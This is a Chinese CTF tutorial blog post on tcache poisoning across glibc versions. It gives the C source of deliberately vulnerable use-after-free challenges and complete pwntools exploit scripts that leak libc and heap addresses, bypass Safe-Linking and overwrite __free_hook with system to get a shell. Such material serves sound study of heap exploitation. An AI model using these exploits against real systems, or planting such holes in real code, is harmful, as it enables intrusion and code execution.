+++
date = '2026-12-15T10:50:16+08:00'
draft = false
title = 'Tcache Poisoning 的版本演进之路'
tags = ["Tcache Poisoning","heap"]
categories = ["CTF"]
summary = "本文记录作者学习 tcache poisoning 的完整过程。按照 glibc 版本演进，从最单纯的利用，到 `key` 保护、Safe-Linking 保护，一步一步看防护如何加强、利用如何应对"
+++

---

## 前置知识

glibc 2.26 引入了 **tcache（per-thread cache）**，本意是加速小内存分配：每个线程维护一个缓存，`free` 的小块优先进入 tcache，`malloc` 时优先从 tcache 取，避免频繁加锁走慢路径

关键结构在堆的开头：

```c
struct tcache_perthread_struct {
    uint16_t counts[64];   // 每个 size 的空闲块数量（2.29 前是 char）
    void *entries[64];     // 每个 size 的链表头
};
```

每个 size 对应一条**单链表**，链表节点就是被释放的 chunk 本身，用 chunk 用户数据的前 8 字节作为 `fd`（next 指针）

**tcache poisoning 的本质**：如果能改写一个已释放 chunk 的 `fd`，就能让 `malloc` 返回**任意地址**

```c
free(A)                 → tcache: A → NULL
edit(A, fd = target)    → tcache: A → target
malloc()  → 返回 A       → tcache: target
malloc()  → 返回 target  ← 任意地址分配
```

这条链的每一环，在不同 glibc 版本上会遇到不同的检查。下面按版本走

### 一些小补充（可以不看）

#### tcache_perthread_struct 

它是 glibc 用来**管理每个线程 tcache 的核心数据结构**。一个线程一个，程序首次调用 `malloc` 时在堆开头分配出来，之后所有 tcache 的链头和计数都存这里

##### 结构体定义

glibc 2.29–2.33 的版本：

```c
typedef struct tcache_perthread_struct {
    uint16_t counts[TCACHE_MAX_BINS];   // 64 个 size 各自的空闲块数量
    tcache_entry *entries[TCACHE_MAX_BINS];  // 64 个 size 各自的链表头
} tcache_perthread_struct;
```

`TCACHE_MAX_BINS = 64`，对应 `chunk_size` 从 `0x20` 到 `0x410`，每 `0x10` 一档

|字段|作用|
|---|---|
|`counts[i]`|第 `i` 号 size 的 tcache 里现在有几个 chunk（上限 7）|
|`entries[i]`|第 `i` 号 size 的 tcache 单链表的头指针|

`tcache_entry` 就是被释放的 chunk 本身：

```c
typedef struct tcache_entry {
    struct tcache_entry *next;   // 链表下一节点（Safe-Linking 后加密）
    struct tcache_perthread_struct *key;  // 2.29 起新增，用来检测 double-free
} tcache_entry;
```

注意：`key` 字段的类型就是 `tcache_perthread_struct *`，**2.29–2.33 里它存的就是这个结构体自己的地址**。所以才有“`key` 可以泄露堆地址”的说法

##### 它在堆里的位置

程序第一次 `malloc` 时，glibc 会在堆开头分配这块结构体。glibc 2.32/2.33 下它的 chunk 大小是 **`0x290`**（用户数据 `0x280` + chunk header `0x10`）：

```c
heap_base + 0x000:  tcache_perthread_struct 的 chunk header
heap_base + 0x010:  tcache_perthread_struct 的 user data   ← 结构体起点，key 指向这里
                      ├─ counts[64]   = 128 字节 (uint16_t × 64)
                      └─ entries[64]  = 512 字节 (8 × 64)
                      （合计 0x280 字节）
heap_base + 0x290:  第一个用户 chunk 的 header
heap_base + 0x2a0:  第一个用户 chunk 的 user data（malloc 返回这里）
```

所以：

- **结构体本身的地址** = `heap_base + 0x10`
    
- **第一个用户 chunk 的 user data** = `heap_base + 0x2a0`

这就是下面 `easy_tcache_blind` 里 `heap_base = key - 0x10`、`pos = heap_base + 0x2a0` 的来历

##### 它怎么工作

**`free(ptr)` 时**：

1. 算 `ptr` 对应的 size 索引 `i`。
    
2. 检查 `counts[i] < 7`。
    
3. 把 `ptr` 的 `next` 设为 `entries[i]`，`entries[i] = ptr`，`counts[i]++`。
    
4. 写入 `ptr->key = tcache_key`（2.29+）。
    
**`malloc(size)` 时**：

1. 算 `size` 对应的索引 `i`。
    
2. 若 `counts[i] > 0`：取 `entries[i]`，`entries[i] = entries[i]->next`，`counts[i]--`，返回该 chunk
    
3. 否则走常规 bin 路径
    
`counts[i]` 上限是 **7**，这是 tcache 的标志性数字。tcache 满了以后，`free` 的 chunk 就会流向 fastbin 或 unsorted bin——**House of Botcake 就是利用这个“满 7 溢出”**

##### 攻击面

###### 1. 覆盖 `counts` 数组

如果能让某个 `counts[i]` 变成一个超大值，后续 `free` 就会一直认为 tcache 没满，**不会溢出到 unsorted bin**；反过来，把 `counts[i]` 清零可以让 `malloc` 认为 tcache 空，走常规路径。`counts` 在 `heap_base + 0x10`，需要知道堆基址才能定位

###### 2. 覆盖 `entries` 数组

直接改 `entries[i]` 等价于改链表头，是另一种形式的 tcache poisoning。但通常不如改 chunk 的 `fd` 直接，因为要先把任意写打到 `entries` 上

###### 3. 通过 `key` 泄露它的地址

2.29–2.33 里，`key` 字段存的就是 `tcache_perthread_struct` 的地址。`show` 一个刚 `free` 的 chunk 的 `+0x08` 就能读到它，减 `0x10` 得 `heap_base`。这正是 `easy_tcache_blind` 的泄露手法

###### 4. 利用 `counts` 溢出做 Botcake

House of Botcake 的核心就是先 `free` 7 个同 size chunk 把 `counts[i]` 填到 7，让第 8 个 chunk 溢出到 unsorted bin，从而**避开 `key` 的写入**，再制造重叠

##### 版本变化

|glibc|`counts` 类型|结构体大小（用户数据）|备注|
|---|---|---|---|
|2.26–2.30|`char counts[64]`|`0x240`|第一个用户 chunk 在 `heap_base + 0x260`|
|**2.31–2.33**|`uint16_t counts[64]`|`0x280`|第一个用户 chunk 在 `heap_base + 0x2a0`|
|2.34+|`uint16_t counts[64]`|`0x280`|`key` 改成随机值，不再指向结构体|
|2.42+|同 2.34+|同|引入 **delayed tcache init**，结构体不再在首次 `malloc` 时分配，位置可能变化|

**2.31 的那个 `char → uint16_t` 变化**，就是结构体从 `0x240` 涨到 `0x280` 的原因，也是 `0x2a0` 这个偏移只适用于 2.31+ 的原因。做 `easy_tcache_blind` 时如果用 2.31 的 libc 却写 `0x2a0`，`assert enc_fd == (pos >> 12)` 会直接失败——这就是自检的价值

##### 总结

`tcache_perthread_struct` 是**每个线程的 tcache 管理表**，在堆开头，包含 `counts[64]`（各 size 的块数，上限 7）和 `entries[64]`（各 size 的链表头）。它是 tcache 的“大本营”：**改它的 `counts` 能控制溢出行为，改它的 `entries` 能直接改链表头，2.29–2.33 里 `key` 字段还存着它自己的地址供泄露堆基址**。它的位置和大小随版本变化（2.31+ 用户数据 `0x280`，第一个用户 chunk 在 `heap_base + 0x2a0`），这也是为什么 Safe-Linking 题的 `pos` 偏移必须按版本校准

---

## glibc 2.26 – 2.28：无保护，纯享版

这个阶段 tcache 刚引入，**没有任何针对 poisoning 的防护**：`fd` 明文存储、没有 double-free 检测、没有对齐检查

### 板子题：`easy_tcache`

**源码**（glibc 2.31 环境，但 2.26–2.28 也适用）：

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

char *notes[16];
size_t sizes[16];

int read_int() {
    char buf[32];
    int n = read(0, buf, 31);
    buf[n] = 0;
    return atoi(buf);
}

void menu() {
    puts("1. add");
    puts("2. delete");
    puts("3. show");
    puts("4. edit");
    puts("5. exit");
    printf("> ");
}

void add() {
    printf("index: ");
    int idx = read_int();
    if (idx < 0 || idx >= 16) return;
    printf("size: ");
    int size = read_int();
    if (size <= 0 || size > 0x100) return;
    notes[idx] = malloc(size);
    sizes[idx] = size;
    printf("content: ");
    read(0, notes[idx], size);
}

void delete() {
    printf("index: ");
    int idx = read_int();
    if (idx < 0 || idx >= 16) return;
    free(notes[idx]);
    // 漏洞：没有 notes[idx] = NULL; → UAF
}

void show() {
    printf("index: ");
    int idx = read_int();
    if (idx < 0 || idx >= 16) return;
    write(1, notes[idx], sizes[idx]);
}

void edit() {
    printf("index: ");
    int idx = read_int();
    if (idx < 0 || idx >= 16) return;
    read(0, notes[idx], sizes[idx]);  // UAF
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("printf: %p\n", printf);   // 直接泄露 libc 基址
    while (1) {
        menu();
        switch (read_int()) {
            case 1: add();    break;
            case 2: delete(); break;
            case 3: show();   break;
            case 4: edit();   break;
            case 5: exit(0);
        }
    }
}
```

**漏洞点**：`delete` 之后指针不清空，形成 UAF。可以通过 `edit` 改写已释放 chunk 的 `fd`

**目标**：把 `__free_hook` 覆盖为 `system`，然后 `free` 一个内容为 `/bin/sh` 的 chunk

### Exploit

```python
from pwn import *

context.log_level = 'debug'
p = process('./easy_tcache')
libc = ELF('./libc.so.6')

# 0. 拿 libc 基址（题目直接送了）
p.recvuntil(b'printf: ')
printf_leak = int(p.recvline().strip(), 16)
libc_base   = printf_leak - libc.sym['printf']
system_addr = libc_base + libc.sym['system']
free_hook   = libc_base + libc.sym['__free_hook']

def add(idx, size, content):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'index: ', str(idx).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendafter(b'content: ', content.ljust(size, b'\x00'))

def free_chunk(idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'index: ', str(idx).encode())

def edit(idx, content, size=0x18):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'index: ', str(idx).encode())
    p.send(content.ljust(size, b'\x00'))

# 1. 申请 chunk 并释放，进入 tcache
add(0, 0x18, b'AAAA')
free_chunk(0)                    # tcache[0x20]: A → NULL

# 2. UAF 改写 fd → __free_hook
edit(0, p64(free_hook))

# 3. 两次 malloc 拿 __free_hook
add(1, 0x18, b'BBBB')            # 返回 A，tcache head = __free_hook
add(2, 0x18, p64(system_addr))   # 返回 __free_hook，写 system

# 4. 触发
add(3, 0x18, b'/bin/sh\x00')
free_chunk(3)                    # free → __free_hook("/bin/sh") → system("/bin/sh")

p.interactive()
```

### 为什么打 `__free_hook`

tcache poisoning 给你“任意地址写一次”的能力，但写进去还得有东西**自动执行**它`__free_hook` 恰好满足三个条件：

| 条件 | `__free_hook` 的满足情况 |
|---|---|
| 地址可知 | 在 libc 里，靠 libc 泄露定址 |
| 触发简单 | `free()` 调用时先检查它 |
| 参数可控 | `free(p)` 的 `p` 指向 chunk 用户数据，可以把 `/bin/sh` 写进去 |

`free()` 的源码逻辑：

```c
void __libc_free(void *p) {
    void (*hook)(void *, const void *) = atomic_forced_read(__free_hook);
    if (hook != NULL) {
        (*hook)(p, RETURN_ADDRESS(0));   // 一旦非空，直接调用
        return;
    }
    // ... 正常释放
}
```

`__free_hook` **默认是 NULL**。它不是一个“原本指向 free 的 GOT 项”，而是一个可选拦截器——不设置就走正常流程

~~不过，这里给了基址，把重点放在了投毒这个手法本身，以便于更好理解，现实的题目往往并不会如此，下面会有需要我们自己泄露地址的题~~

---

## glibc 2.29：`key` 登场

2.29 给 `tcache` 引入了两个防护：

**防护一：`key` 字段**。`tcache_entry` 在 `next` 之后新增 8 字节 `key`，放在 chunk 用户数据 **`+0x08`** 处。`free` 时写入 `e->key = tcache_key`（此时是 `tcache_perthread_struct` 的地址）。第二次 `free` 同一个 chunk 时，检查 `e->key == tcache_key`，相等就报：

```
free(): double free detected in tcache 2
```

**防护二：unsorted bin unlink 加固**。经典的 unsorted bin attack 基本失效

### 为什么上一题不受影响

上一题的流程只 `free` 了一次 `chunk1`，之后全是 **UAF** 操作。`key` 检查只发生在 **`free` 路径**，根本没有第二次 `free(chunk1)`，所以它没有被触发

**UAF 和 double-free 是两种不同的事件**：

| | UAF | Double-Free |
|---|---|---|
| `free` 同一块次数 | 1 次 | 2 次 |
| 后续操作 | 用悬空指针 `edit`/`show` | 再次 `free` 同一个指针 |
| `key` 是否参与 | 不参与 | 参与 |

只要你有 UAF，就完全不需要 double-free，也就绕开了 `key`

### 如果要绕 `key`，怎么绕

**思路一：破坏 `key` 字段**。`key` 在 `chunk+0x08`，UAF 写时把它改成任意非 `tcache_key` 值（写 0 就行）。注意要写 16 字节（`p64(0)*2`）同时覆盖 `fd` 和 `key`

**思路二：House of Botcake**。让同一个 chunk 第一次 `free` 时**不进 tcache**（先把 tcache 填满，让它进 unsorted bin，不产生 `key`），再通过合并形成重叠，之后从 tcache 腾出位置时进入 tcache，不存在“二次比对”问题。这是跨版本通用的稳健绕过方案

**注意**：绕 `key` **不需要“猜”它**。`key` 检查只是 `if (e->key == tcache_key)` 一次相等比较，写 0 让它们不等就放行了。这跟 Safe-Linking 需要知道 `pos` 才能算出合法值完全是两回事

---

## glibc 2.31：一个小的元数据变化

`2.31` 把 `tcache_perthread_struct` 的 `counts` 数组从 `char[64]` 扩成了 `uint16_t[64]`。这意味着攻击 tcache 元数据（如覆盖 counts）时 payload 的 padding 需要调整

利用手法上没有质变

---

## 新增需求：自己泄露 libc

到这一步，题目开始不再“送” libc 地址了。需要自己从堆里挖

### 板子题：`easy_tcache_leak`

**改动**：删掉 `printf` 泄露；`size` 上限从 `0x100` 放宽到 **`0x500`**

**为什么放宽到 0x500**：tcache 在 glibc 2.31 里只管理 **≤ 0x410** 的 chunk。申请 `0x500` 的 chunk，`free` 后**不进 tcache**，直接进入 **unsorted bin**——而 unsorted bin 的 `fd`/`bk` 指向 **`main_arena` 内部**，这就是 libc 地址泄露的源头

### 泄露原理：unsorted bin 的 fd 指向哪

unsorted bin 里只有一个 chunk 时，它的 `fd` 和 `bk` 都指向链表头，即 `bin_at(av, 0)`。

`bin_at` 是 glibc 的宏，把第 i 号 bin 的链表头包装成 chunk 指针：

```c
#define bin_at(m, i) \
  (mbinptr)((char *)&((m)->bins[((i) - 1) * 2]) \
            - offsetof(struct malloc_chunk, fd))
```

代入 `i = 0`，在 glibc 2.31 x86-64 下：

```c
main_arena 布局：
  offset 0x00: mutex/flags/have_fastchunks (0x10 字节)
  offset 0x10: fastbinsY[10] (0x50 字节)
  offset 0x60: top
  offset 0x68: last_remainder
  offset 0x70: bins[]          ← 从这里开始

bin_at(main_arena, 0) = main_arena + 0x70 - 0x10 - 0x10 = main_arena + 0x50
```

所以：

```python
libc_base = leaked - libc.sym['main_arena'] - 0x50
```

 **易错点**：很多人写 `- 0x60`，那是相对于 `__malloc_hook` 的基准。因为：

```c
main_arena = __malloc_hook + 0x10
泄露值 = main_arena + 0x50 = __malloc_hook + 0x60
```

**基准和偏移必须成对出现**：

| 基准 | 偏移 |
|---|---|
| `libc.sym['main_arena']` | `+0x50` |
| `libc.sym['__malloc_hook'] + 0x10` | `+0x60` |

### Exploit

```python
# ================= 阶段 1：泄露 libc =================
add(0, 0x500, b'A')        # 0x510 chunk > tcache 上限 0x410
free_chunk(0)              # 进入 unsorted bin，fd = main_arena+0x50

leaked = u64(show(0, 8))   # 只读 fd 的 8 字节
p.recvn(0x500 - 8)         # 清空 show 输出的剩余字节

libc_base = leaked - libc.sym['main_arena'] - 0x50
system_addr = libc_base + libc.sym['system']
free_hook   = libc_base + libc.sym['__free_hook']

# ================= 阶段 2：tcache poisoning =================
add(1, 0x18, b'B')
free_chunk(1)
edit(1, p64(free_hook), 0x18)

add(2, 0x18, b'C')
add(3, 0x18, p64(system_addr))

add(4, 0x18, b'/bin/sh\x00')
free_chunk(4)

p.interactive()
```

**关键点**：

- `0x500` 的 chunk 一直躺在 unsorted bin，**不要再申请 `0x500`**，否则会被切分，`main_arena` 指针被覆盖。
- 泄露是一次性的，拿到就够，后续全部走 `0x20` 小 chunk 做 poisoning。

---

## glibc 2.32：Safe-Linking 降临

2.32 引入了 **Safe-Linking**：tcache 和 fastbin 的 `fd` 指针**不再明文存储**，而是：

```c
stored_fd = real_ptr ^ (pos >> 12)
```

- `pos`：**存放这个 `fd` 字段的地址**，即**当前 chunk 的 user data 起始地址**
- `real_ptr`：你想让链表指向的真实地址

取出来时 glibc 做 `real_ptr = stored_fd ^ (pos >> 12)` 还原。

**所以你要写 `__free_hook`，不能写 `p64(free_hook)`，而要写 `p64(free_hook ^ (pos >> 12))`**。

### 重要：`pos` 是 user data，不是 header

Safe-Linking 的 `pos` 是“`fd` 字段在哪”，`fd` 在 **chunk 用户数据**里（偏移 +0x00），不在 header 里。所以：

```c
pos = chunk 的 user data 地址 = chunk_header + 0x10
```

这跟 House of Force 里的 `top` 指针（指向 header）恰好相反，别混。

### 板子题：`easy_tcache_safelink`

**环境**：glibc 2.33（Safe-Linking 已启用，`__free_hook` 还在）
**改动**：删掉 `printf` 泄露；`add` 时打印 chunk 地址（先降低难度，聚焦 Safe-Linking 本身）。

```c
notes[idx] = malloc(size);
sizes[idx] = size;
printf("chunk at: %p\n", notes[idx]);   // 送地址
printf("content: ");
read(0, notes[idx], size);
```

### Exploit

```python
# ================= 阶段 1：泄露 libc =================
add(0, 0x500, b'A')
free_chunk(0)
leaked = u64(show(0, 8))
p.recvn(0x500 - 8)
libc_base = leaked - libc.sym['main_arena'] - 0x50
system_addr = libc_base + libc.sym['system']
free_hook   = libc_base + libc.sym['__free_hook']

# ================= 阶段 2：Safe-Linking poisoning =================
a_addr = add(1, 0x18, b'B')   # 题目打印的 chunk1 user data 地址
free_chunk(1)                 # fd 被加密为 (a_addr >> 12)

# 关键计算：pos = a_addr（fd 字段在 user data 起始）
stored = free_hook ^ (a_addr >> 12)
edit(1, p64(stored), 0x18)

add(2, 0x18, b'C')                # 返回 chunk1，tcache head = __free_hook
add(3, 0x18, p64(system_addr))    # 返回 __free_hook，写 system

add(4, 0x18, b'/bin/sh\x00')
free_chunk(4)

p.interactive()
```

**关键点**：

- 阶段 1 泄露 libc **不受 Safe-Linking 影响**——Safe-Linking 只保护 tcache 和 fastbin 的 `fd`，unsorted bin 是双向链表，`fd`/`bk` 依然明文。
- `stored = free_hook ^ (a_addr >> 12)`，其中 `pos` 用的是**当前 chunk** 的地址，不是目标地址。

### 一个额外福利：`enc_fd` 自检

tcache 里只有一个 chunk 时，`fd = NULL`。加密后：

```c
stored_fd = NULL ^ (pos >> 12) = pos >> 12
```

你 `show` 出来读到的就是 `pos >> 12`——**堆页地址直接泄露**。这个性质可以拿来自检：如果算出来的 `pos >> 12` 跟泄露的 `enc_fd` 对不上，说明 `pos` 算错了。

---

## 难度加码：题目不再送地址

上一题 `add` 打印了 `chunk at`，这是出题人的仁慈。真实题目往往不给。这时你需要**自己拿到 `pos`**。

### 板子题：`easy_tcache_blind`

**改动**：删掉 `printf("chunk at: ...")`。

### 核心：用 `key` 字段泄露堆地址

glibc 2.32–2.33 下，tcache 里只有一个 chunk 时，它的用户数据布局：

```c
chunk user data:
  +0x00: fd   ← Safe-Linking 加密，值 = pos >> 12
  +0x08: key  ← 明文 tcache_perthread_struct 地址
```

`key` 指向 `tcache_perthread_struct` 的 user data，它在堆开头：

```c
heap_base + 0x000:  tcache_perthread_struct 的 chunk header
heap_base + 0x010:  tcache_perthread_struct 的 user data  ← key 指向这里
heap_base + 0x290:  chunk 0 的 chunk header
heap_base + 0x2a0:  chunk 0 的 user data (fd 在这里)        ← malloc(0x18) 返回这里
```

所以：

```python
heap_base = key - 0x10
pos       = heap_base + 0x2a0
```

`0x2a0` 的来历：`tcache_perthread_struct` 的 chunk 大小在 2.32/2.33 是 `0x290`（用户数据 `0x280` + header `0x10`），所以第一个用户 chunk 的用户数据在 `heap_base + 0x10 + 0x290 = heap_base + 0x2a0`。

 **这个偏移依赖版本**：glibc 2.31 是 `0x260`，2.34+ 因 `counts` 变化又不同。用下面的自检抓错。

### Exploit

```python
# ================= 阶段 1：用 key 泄露堆基址 =================
add(0, 0x18, b'A')            # chunk0 = 第一个用户 chunk
free_chunk(0)                 # 进 tcache：fd 被加密，key 写入

data = show_raw(0, 0x10)      # 读 16 字节：fd(8) + key(8)
p.recvn(0x18 - 0x10)          # 清掉 show 剩余输出
enc_fd = u64(data[0:8])
key    = u64(data[8:16])

heap_base = key - 0x10
pos       = heap_base + 0x2a0

# 自检：tcache 只有 chunk0 自己，fd = NULL，加密后 = pos >> 12
assert enc_fd == (pos >> 12), \
    f"pos 算错了: enc_fd={hex(enc_fd)}, pos>>12={hex(pos >> 12)}"

# ================= 阶段 2：泄露 libc =================
add(1, 0x500, b'B')
free_chunk(1)
leaked = u64(show_raw(1, 8))
p.recvn(0x500 - 8)
libc_base = leaked - libc.sym['main_arena'] - 0x50
system_addr = libc_base + libc.sym['system']
free_hook   = libc_base + libc.sym['__free_hook']

# ================= 阶段 3：Safe-Linking poisoning =================
stored = free_hook ^ (pos >> 12)
edit(0, p64(stored), 0x18)

add(2, 0x18, b'C')
add(3, 0x18, p64(system_addr))

add(4, 0x18, b'/bin/sh\x00')
free_chunk(4)

p.interactive()
```

**关键点**：

- **先堆后 libc**：先 `add(0, 0x18)` 拿堆基址（此时堆布局干净，chunk0 固定在 `+0x2a0`），再 `add(1, 0x500)` 泄露 libc。反过来做，unsorted bin 切分会搞乱 chunk0 的位置
- `add(1, 0x500)` 从 **top chunk** 分配，**不碰 tcache 链表**，所以 chunk0 依然是 tcache head
- `assert enc_fd == (pos >> 12)` 是整个 exploit 的安全网，`0x2a0` 对不对一测便知

---

## glibc 2.34+：hook 之死

2.34 做了一件对攻击者影响巨大的事：**`__free_hook` / `__malloc_hook` / `__realloc_hook` 被彻底移除**。你前面所有 exploit 的最后一步“写 `system` 到 hook”失效了。

同时 `key` 从 `tcache_perthread_struct` 地址换成了**进程全局随机 `tcache_key`**。这意味着：

| 用途 | 2.29–2.33 | 2.34+ |
|---|---|---|
| 绕 double-free 检测 | 写 0 即可 | **依然写 0 即可** |
| 用 `key` 泄露堆地址 | 有效 | **失效**（随机值无地址意义） |

注意：`key` 随机化**没有**让 double-free 绕过变难，因为绕过靠的从来是“写个不一样的值”，不是“知道原值”。

### 现代替代目标

`__free_hook` 消失后，攻击重心转向：

- **FSOP（IO_FILE）**：伪造 `_IO_FILE` 结构体 + vtable，劫持 `printf`/`exit` 时的 I/O 分派。最经典的是 **House of Apple 2**
- **exit handlers**：`__exit_funcs` 链表的函数指针

**House of Apple 2 的链条**依然是：UAF → 泄露 libc 和堆地址 → tcache poisoning 把 `fd` 指向 `_IO_list_all` → 构造伪造的 `_IO_FILE` → 程序 `exit` 时触发 `system`。Safe-Linking 的计算方式不变，只是**目标从 `__free_hook` 换成了 `_IO_list_all`**

---

## 版本对照总表

| glibc | tcache | `key` | Safe-Linking | `__free_hook` | 首选打法 |
|---|---|---|---|---|---|
| ≤ 2.25 | 无 | — | — | 有 | fastbin dup、unsorted bin attack、House of Force |
| 2.26–2.28 | 有 | 无 | 无 | 有 | **纯 tcache poisoning** |
| 2.29–2.31 | 有 | 有（可预测） | 无 | 有 | poisoning + 绕 `key`（UAF 改 key/写 0 或 Botcake） |
| 2.32–2.33 | 有 | 有（可预测，可泄堆地址） | 有 | 有 | 泄露堆地址 + 加密 `fd` + 打 hook |
| 2.34+ | 有 | 有（随机） | 有 | **删除** | 泄露堆地址 + FSOP（House of Apple 2） |

---

## 完整利用链模板（2.32–2.33）

把前面所有东西串起来，现代（但 hook 还在）的 tcache poisoning 标准流程：

```c
1. 泄露堆基址
   ├─ 方法 A：题目送地址（easy_tcache_safelink）
   └─ 方法 B：show 读 key 字段 → heap_base = key - 0x10（easy_tcache_blind）
              pos = heap_base + 0x2a0，assert enc_fd == pos >> 12 自检

2. 泄露 libc
   ├─ 申请 > 0x410 的 chunk，free 进 unsorted bin
   └─ show 读 fd → libc_base = leaked - main_arena - 0x50

3. tcache poisoning
   ├─ 申请小 chunk，free 进 tcache
   ├─ stored = target ^ (pos >> 12)       ← Safe-Linking
   ├─ edit 改 fd 为 stored
   ├─ malloc 返回原 chunk
   └─ malloc 返回 target

4. 写目标并触发
   ├─ target = __free_hook，写入 system
   └─ 申请 /bin/sh chunk，free 它 → system("/bin/sh")
```

---

## 几个容易踩的坑

**坑 1：`main_arena + 0x50` vs `__malloc_hook + 0x60`**

基准和偏移必须成对。写 `libc.sym['main_arena']` 就减 `0x50`，写 `__malloc_hook + 0x10` 才减 `0x60`。

**坑 2：Safe-Linking 的 `pos` 是当前 chunk 地址，不是目标地址**

`stored = target ^ (pos >> 12)`，`pos` 是**你正在改 `fd` 的那个 chunk 的 user data 地址**，不是 `target` 的地址。用错了解密出的指针就歪了。

**坑 3：`pos` 是 user data，不是 header**

`fd` 字段在用户数据里，`pos = chunk_header + 0x10`。House of Force 里 `top` 指向 header，两者差 `0x10`，别混。

**坑 4：`0x2a0` 是版本相关的**

glibc 2.32/2.33 是 `0x2a0`，2.31 是 `0x260`。永远用 `assert enc_fd == (pos >> 12)` 自检。

**坑 5：`show` 之后要清空剩余输出**

`show` 用 `write(1, ptr, size)` 输出完整 `size` 字节。只 `recvn(8)` 拿 `fd`，缓冲区里还剩 `size - 8` 字节垃圾，不清掉会污染后续 `sendlineafter` 的匹配。

**坑 6：泄露完大 chunk 不要再申请同样大小**

一旦再 `malloc(0x500)`，glibc 会从 unsorted bin 切分，`main_arena` 指针被覆盖。泄露是一次性的。

**坑 7：`key` 绕过不需要猜**

`key` 检查是 `if (e->key == tcache_key)`，写 0 让它们不等就放行。这跟 Safe-Linking 需要知道 `pos` 才能算出合法值完全是两回事。

---

## 总结

tcache poisoning 的演进史，本质上是一场**“保护加强 → 绕过跟进”**的攻防。从 2.26 的毫无防备，到 2.29 的 `key`，到 2.32 的 Safe-Linking，到 2.34 的 hook 移除，每一步防护都逼着攻击者多理解一层机制：

- `key` 让我们理解 “`double-free` 和 `UAF` 是两种不同事件”；
- `Safe-Linking` 让我们理解“指针的存放位置 `pos` 本身也是攻击面”；
- `hook` 移除让我们理解“被自动调用的函数指针不止一处”。

只要每一步都搞清楚**为什么这个保护有效、为什么这个绕过成立**，换到下一个版本也只是“在 payload 前加一行异或”或“把目标从 hook 换成 `_IO_list_all`”而已
